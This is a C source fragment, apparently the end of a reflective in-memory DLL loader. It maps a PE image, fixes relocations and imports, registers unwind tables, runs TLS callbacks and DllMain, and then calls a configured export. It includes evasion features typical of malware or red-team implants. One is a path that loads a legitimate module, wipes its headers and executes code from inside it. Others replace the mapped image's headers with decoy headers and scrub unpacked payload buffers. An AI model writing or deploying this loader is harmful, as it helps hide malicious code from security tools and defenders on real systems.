  if (!parse_pe(raw, raw_len, &p)) { status = BAD_PE; goto done; }
  if (!config.export_rva || !executable(&p, config.export_rva) ||
      (p.entry && !executable(&p, p.entry))) { status = EXPORT; goto done; }
  if (config.flags & 16) {
    u32 path_len;
    if (!string_len(config.path, sizeof(config.path), 0, sizeof(config.path), &path_len)) { status = BAD_CONFIG; goto done; }
    native_module = load_module(&a, config.path, path_len);
    if (!native_module) { status = IMPORTS; goto done; }
    if (config.flags & 4) {
      if (protect_view(&a, native_module, p.headers, PAGE_READWRITE) < 0) { status = PROTECTION; goto done; }
      memset(native_module, 0, p.headers);
      if (protect_view(&a, native_module, p.headers, PAGE_READONLY) < 0) { status = PROTECTION; goto done; }
    }
    if (unpacked) { memset(unpacked, 0, raw_len); a.free(unpacked, 0, MEM_RELEASE); unpacked = 0; }
    ((export_fn)(native_module + config.export_rva))();
    goto done;
  }
  if (!section_image(&a, &p, &section, &image, &decoy_headers)) { status = ALLOCATION; goto done; }
  modules = a.alloc(0, MAX_MODULES * sizeof(void *), MEM_COMMIT_RESERVE, PAGE_READWRITE);
  if (!image || !modules) { status = ALLOCATION; goto done; }
  memcpy(image, raw, p.headers);
  for (u32 i = 0; i < p.section_count; ++i) {
    const u8 *s = p.sections + i * 40;
    u32 size = read32(s + 16);
    if (size) memcpy(image + read32(s + 12), raw + read32(s + 20), size);
  }
  if (!relocations(image, &p)) { status = RELOCATION; goto done; }
  if (!imports(&a, image, &p, modules, &count, 0) || !imports(&a, image, &p, modules, &count, 1)) {
    status = IMPORTS; goto done;
  }
  a.close(section); section = 0;
  if (config.flags & 4) {
    if (config.flags & 8) memcpy(image, decoy_headers, p.headers);
    else memset(image, 0, p.headers);
  }
  status = protect_image(&a, image, &p);
  if (status) goto done;
#if IS_64
  {
    u32 rva = read32(p.data_dirs + 3 * 8), length = read32(p.data_dirs + 3 * 8 + 4);
#if defined(__aarch64__)
    const u32 record_size = 8;
#else
    const u32 record_size = 12;
#endif
    if (rva) {
      if (length % record_size || !a.add_table(image + rva, length / record_size, (u64)(uptr)image)) {
        status = UNWIND; goto done;
      }
      function_table = image + rva;
    }
  }
#endif
  if (!tls_callbacks(image, &p)) { status = TLS; goto done; }
  if (p.entry && !((dllmain_fn)(image + p.entry))(image, 1, 0)) { status = DLL_INIT; goto done; }
  if (modules) {
    memset(modules, 0, MAX_MODULES * sizeof(void *));
    a.free(modules, 0, MEM_RELEASE); modules = 0;
  }
  if (unpacked) {
    memset(unpacked, 0, raw_len);
    a.free(unpacked, 0, MEM_RELEASE); unpacked = 0;
  }
  if (decoy_headers) { memset(decoy_headers, 0, p.headers); a.free(decoy_headers, 0, MEM_RELEASE); decoy_headers = 0; }
  ((export_fn)(image + config.export_rva))();
  /* Successful DLLs, dependencies and unwind registration stay resident:
   * Go/Rust runtimes can retain threads and callbacks after this return. */
done:
  if (status) {
    if (function_table) a.delete_table(function_table);
    while (count) a.unload(modules[--count]);
    if (native_module) a.unload(native_module);
    if (image) a.unmap_view((void *)(uptr)-1, image);
  }
  if (section) a.close(section);
  if (decoy_headers) { memset(decoy_headers, 0, p.headers); a.free(decoy_headers, 0, MEM_RELEASE); }
  if (modules) { memset(modules, 0, MAX_MODULES * sizeof(void *)); a.free(modules, 0, MEM_RELEASE); }
  if (unpacked) { memset(unpacked, 0, raw_len); a.free(unpacked, 0, MEM_RELEASE); }
  if (a.kernel_ref) a.unload(a.kernel_ref);
  return status;
}
